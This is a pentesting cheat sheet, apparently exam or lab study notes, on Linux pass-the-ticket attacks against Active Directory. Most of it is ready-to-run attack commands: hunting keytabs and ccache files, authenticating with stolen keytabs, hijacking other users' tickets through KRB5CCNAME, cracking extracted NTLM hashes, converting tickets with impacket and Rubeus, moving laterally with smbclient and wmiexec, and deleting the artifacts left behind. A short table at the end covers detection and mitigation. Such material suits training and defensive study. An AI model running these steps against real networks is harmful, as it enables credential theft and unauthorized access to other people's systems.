# 🎫 14_Pass_The_Ticket_Linux
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ CREDS_HUB]]

> [!TLDR]
> **WHEN:** You have access to a domain-joined Linux machine and need to move laterally to Windows/AD infrastructure without plaintext passwords.
>
> **FLOW:** ENUMERATE AD INTEGRATION → HUNT KEYTABS / CCACHE FILES → EXTRACT OR IMPORT TICKET → LATERAL MOVEMENT (SMB/WinRM)
>
> **PRIMARY CHECKS:** `realm list`, `klist`, `find / -name "*keytab*"`, `export KRB5CCNAME`, `impacket-ticketConverter`
>
> **GOAL:** Abuse Kerberos authentication artifacts (keytabs, credential caches) on Linux systems to authenticate to Active Directory services, enabling seamless cross-platform lateral movement.

---

## 🎯 OBJECTIVE

Exploit the trust relationship between Linux and Active Directory. Domain-joined Linux machines store Kerberos tickets (in `ccache` files) and service keys (in `keytab` files). By locating and importing these artifacts, attackers can impersonate users or computer accounts to access Windows shares, execute remote commands, and escalate privileges across the hybrid environment.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Check for domain integration services
ps -ef | grep -iE "winbind|sssd"

# Search for keytab files system-wide
find / -name "*keytab*" -ls 2>/dev/null

# Search for ccache files in /tmp
ls -la /tmp/krb5cc_* 2>/dev/null
```

## Manual

### AD Integration Verification
```bash
# Check if machine is domain-joined
realm list

# Check Kerberos configuration
cat /etc/krb5.conf

# Check current user's ccache environment variable
env | grep -i krb5
```

> [!CHECK]  
> **Look for:**
> - `realm list` output showing `configured: kerberos-member` and `server-software: active-directory`.
> - World-readable or writable `.keytab` files (e.g., `-rw-rw-rw-`).
> - `ccache` files in `/tmp` owned by high-value users (e.g., `julio@inlanefreight.htb`).

---

# 🧭 02 — DECISION TREE

```text
                     DOMAIN-JOINED LINUX MACHINE
                          │
                          ▼
                 Check Authentication Artifacts
                    │
        ┌───────────┼───────────┐
        ▼           ▼           ▼
    Keytab File   ccache File   Crontab/Scripts
        │           │           │
        ▼           ▼           ▼
    Can you read  Are you root? Hunt for kinit
    the file?     (Required)    commands
        │           │           │
       YES         YES          YES
        │           │           │
        ▼           ▼           ▼
    Extract Hash  Export        Import Ticket
    OR kinit      KRB5CCNAME    via kinit
        │           │           │
        └─────┬─────┴─────┬─────┘
              ▼           ▼
         Verify Ticket (klist)
              │
              ▼
         Cross-Platform Attack
         (impacket / evil-winrm)
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Keytab File Abuse

> [!WHEN]  
> You discover a `.keytab` file (e.g., in `/opt/`, `/home/`, or `/etc/`) and have read access.

### EXPLOIT (Direct Authentication)
```bash
# 1. List principals in the keytab
klist -k -t /opt/specialfiles/carlos.keytab

# 2. Authenticate using the keytab (Note: Realm is CASE-SENSITIVE)
kinit carlos@INLANEFREIGHT.HTB -k -t /opt/specialfiles/carlos.keytab

# 3. Verify the imported ticket
klist

# 4. Test access to a Windows share
smbclient //dc01/carlos -k -c "ls" -no-pass
```

### EXPLOIT (Hash Extraction & Cracking)
If you want the plaintext password for other services:
```bash
# Extract hashes using KeyTabExtract
python3 keytabextract.py /opt/specialfiles/carlos.keytab

# Output provides NTLM and AES hashes. Crack the NTLM hash:
hashcat -m 1000 a738f92b3c08b424ec2d99589a9cce60 /usr/share/wordlists/rockyou.txt
```

---

## Attack Vector 2 — ccache File Abuse

> [!WHEN]  
> You have `root` privileges and find active Kerberos credential cache (`ccache`) files belonging to other users in `/tmp`.

### EXPLOIT
```bash
# 1. Identify target ccache file (check ownership and timestamps)
ls -la /tmp/krb5cc_*

# 2. Copy the target's ccache file to a safe location
cp /tmp/krb5cc_647401106_9JBodG /root/julio_ticket

# 3. Set the environment variable to point to the stolen ticket
export KRB5CCNAME=/root/julio_ticket

# 4. Verify the ticket is loaded for the target user
klist

# 5. Execute lateral movement (e.g., access C$ or user share)
smbclient //dc01/julio -k -c "get julio.txt" -no-pass
```

---

## Attack Vector 3 — Cross-Platform Ticket Conversion

> [!WHEN]  
> You have a Linux `ccache` file but need to attack from a Windows machine (or vice versa).

### EXPLOIT
```bash
# ON LINUX: Convert ccache to Windows .kirbi format
impacket-ticketConverter /root/julio_ticket julio.kirbi

# Transfer julio.kirbi to Windows attack host.

# ON WINDOWS: Import the ticket using Rubeus
Rubeus.exe ptt /ticket:C:\tools\julio.kirbi

# Verify and attack
klist
dir \\dc01\julio
```
*(Reverse the process with `impacket-ticketConverter julio.kirbi julio.ccache` to go Windows → Linux).*

---

## Attack Vector 4 — Computer Account Keytab

> [!WHEN]  
> You need to access a computer-specific share (e.g., `\\DC01\LINUX01`) and have access to the machine's default keytab.

### EXPLOIT
```bash
# 1. Authenticate as the computer account (Quotes are REQUIRED around the principal)
kinit 'LINUX01$@INLANEFREIGHT.HTB' -k -t /etc/krb5.keytab

# 2. Verify computer ticket
klist

# 3. Access the computer share
smbclient //dc01/linux01 -k -c "get flag.txt" -no-pass
```

---

# 🧪 04 — VERIFICATION

After exploitation:

```bash
# Verify ticket validity and principal
klist

# Verify network access via Kerberos
proxychains impacket-wmiexec dc01.inlanefreight.htb -k -no-pass
```

> [!SUCCESS]  
> `klist` shows a valid TGT/TGS for the target principal, and `smbclient` or `impacket` tools authenticate successfully without prompting for a password.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Leaving copied ccache files or modified environment variables can be a forensic artifact.

### Action
```bash
# 1. Destroy the imported ticket cache
kdestroy

# 2. Unset the environment variable
unset KRB5CCNAME

# 3. Delete copied ccache files
rm -f /root/julio_ticket

# 4. Revert any /etc/hosts or proxychains modifications made for the attack
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
LINUX PASS THE TICKET
│
├── 1. Confirm AD Join: `realm list`
├── 2. Hunt Artifacts:
│      ├── Keytabs: `find / -name "*keytab*"`
│      └── Ccache: `ls -la /tmp/krb5cc_*` (Requires Root)
├── 3. Exploit:
│      ├── Keytab: `kinit USER@REALM -k -t file.keytab`
│      └── Ccache: `export KRB5CCNAME=/path/to/file`
├── 4. Verify: `klist`
└── 5. Lateral Move: `smbclient //dc/share -k` OR `impacket-wmiexec -k`
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Command |
|---|---|
| Check AD Join | `realm list` |
| Find Keytabs | `find / -name "*keytab*" -ls 2>/dev/null` |
| List Keytab Principals | `klist -k -t /path/to/file.keytab` |
| Auth via Keytab | `kinit USER@REALM -k -t /path/to/file.keytab` |
| Extract Keytab Hashes | `python3 keytabextract.py file.keytab` |
| Find Ccache Files | `ls -la /tmp/krb5cc_*` |
| Import Ccache | `export KRB5CCNAME=/path/to/ccache_file` |
| Verify Tickets | `klist` |
| Destroy Tickets | `kdestroy` |
| Convert Ticket Format | `impacket-ticketConverter input.ccache output.kirbi` |
| Computer Auth | `kinit 'COMPUTER$@REALM' -k -t /etc/krb5.keytab` |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection | Mitigation |
|---|---|---|
| Keytab Theft | Unusual `kinit` usage; file access audits on `.keytab` files | Restrict keytab permissions to `600` or `640`; rotate service account passwords regularly. |
| ccache Abuse | Root processes reading `/tmp/krb5cc_*` files owned by other users | Implement strict `sudo` policies; monitor `/tmp` for unauthorized access. |
| Cross-Platform | Kerberos authentication from Linux IPs to Windows SMB/RPC | Monitor for anomalous source IPs accessing high-value Windows shares. |
| Crontab Abuse | Discovery of `kinit` commands in user or system crontabs | Audit cron jobs for hardcoded credentials or keytab usage; use dedicated, restricted service accounts. |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **Linux is the bridge to the Windows domain.** In hybrid environments, domain-joined Linux servers are often less hardened than Windows endpoints but hold the exact same Kerberos keys. A world-readable `keytab` or a root shell that can read `/tmp/krb5cc_*` files is a golden ticket to the entire Active Directory infrastructure. Always check `realm list` and hunt for `.kt` or `.keytab` extensions in user directories and cron jobs.

> [!TLDR]  
> **1. `realm list` → 2. Find Keytab/ccache → 3. `kinit` or `export KRB5CCNAME` → 4. `klist` → 5. Lateral Move (`-k`).**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ CREDS_HUB]]  ·  Manual home → [[README]]

